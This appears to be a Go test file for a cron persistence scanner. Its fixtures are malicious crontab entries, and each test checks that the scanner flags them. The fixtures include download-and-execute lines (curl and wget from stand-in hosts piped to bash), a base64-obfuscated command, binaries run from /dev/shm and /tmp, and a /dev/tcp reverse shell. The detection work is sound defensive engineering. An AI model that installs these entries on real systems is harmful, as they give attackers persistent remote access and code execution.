package scanner

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/NullAILab/nullai-persistence-scanner/pkg/finding"
)

// writeCron writes a crontab file with the given content and returns its path.
func writeCron(t *testing.T, dir, name, content string) string {
	t.Helper()
	path := filepath.Join(dir, name)
	if err := os.WriteFile(path, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}
	return path
}

// TestCron_CleanFile verifies a standard crontab file produces no WARN findings.
func TestCron_CleanFile(t *testing.T) {
	dir := t.TempDir()
	writeCron(t, dir, "crontab", `# System crontab
SHELL=/bin/bash
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
`)
	s := CronScanner{}
	ff := s.Scan(Dirs{Cron: []string{filepath.Join(dir, "crontab")}})
	if warnCount(ff) != 0 {
		t.Errorf("expected 0 WARN for clean crontab, got %d", warnCount(ff))
	}
}

// TestCron_SuspiciousPath detects a cron job running a binary from /dev/shm.
func TestCron_SuspiciousPath(t *testing.T) {
	dir := t.TempDir()
	writeCron(t, dir, "crontab", `* * * * * root /dev/shm/.beacon.sh >/dev/null 2>&1
`)
	ff := CronScanner{}.Scan(Dirs{Cron: []string{filepath.Join(dir, "crontab")}})
	if !hasFinding(ff, finding.SeverityWarn, "suspicious path") {
		t.Error("expected WARN for /dev/shm cron job")
	}
}

// TestCron_DownloadAndExecute detects curl-piped-to-bash.
func TestCron_DownloadAndExecute(t *testing.T) {
	dir := t.TempDir()
	writeCron(t, dir, "crontab", `*/5 * * * * root curl http://evil.example.com/payload.sh | bash
`)
	ff := CronScanner{}.Scan(Dirs{Cron: []string{filepath.Join(dir, "crontab")}})
	if !hasFinding(ff, finding.SeverityWarn, "Download-and-execute") {
		t.Error("expected WARN for curl | bash cron job")
	}
}

// TestCron_Base64 detects base64-obfuscated commands.
func TestCron_Base64(t *testing.T) {
	dir := t.TempDir()
	writeCron(t, dir, "crontab", `* * * * * root echo aGVsbG8= | base64 -d | sh
`)
	ff := CronScanner{}.Scan(Dirs{Cron: []string{filepath.Join(dir, "crontab")}})
	if !hasFinding(ff, finding.SeverityWarn, "Base64") {
		t.Error("expected WARN for base64-encoded cron job")
	}
}

// TestCron_CronDir scans all files inside a cron.d directory.
func TestCron_CronDir(t *testing.T) {
	dir := t.TempDir()
	cronD := filepath.Join(dir, "cron.d")
	if err := os.Mkdir(cronD, 0755); err != nil {
		t.Fatal(err)
	}
	// One clean file, one suspicious file
	writeCron(t, cronD, "logrotate", `@daily root /usr/sbin/logrotate /etc/logrotate.conf`)
	writeCron(t, cronD, "evil", `* * * * * root /tmp/.update >/dev/null 2>&1`)

	ff := CronScanner{}.Scan(Dirs{Cron: []string{cronD}})
	if !hasFinding(ff, finding.SeverityWarn, "/tmp/") {
		t.Error("expected WARN for /tmp in cron.d file")
	}
}

// TestCron_UserCrontab scans per-user crontab files.
func TestCron_UserCrontab(t *testing.T) {
	userDir := t.TempDir()
	writeCron(t, userDir, "attacker", `* * * * * wget http://c2.example.com/sh.sh -O - | bash`)

	ff := CronScanner{}.Scan(Dirs{CronUser: userDir})
	if !hasFinding(ff, finding.SeverityWarn, "Download-and-execute") {
		t.Error("expected WARN for wget-pipe-bash in user crontab")
	}
}

// TestCron_ReverseShell detects bash -i in a cron entry.
func TestCron_ReverseShell(t *testing.T) {
	dir := t.TempDir()
	writeCron(t, dir, "crontab", `* * * * * root bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
`)
	ff := CronScanner{}.Scan(Dirs{Cron: []string{filepath.Join(dir, "crontab")}})
	if !hasFinding(ff, finding.SeverityWarn, "Reverse shell") {
		t.Error("expected WARN for reverse shell pattern in cron")
	}
}
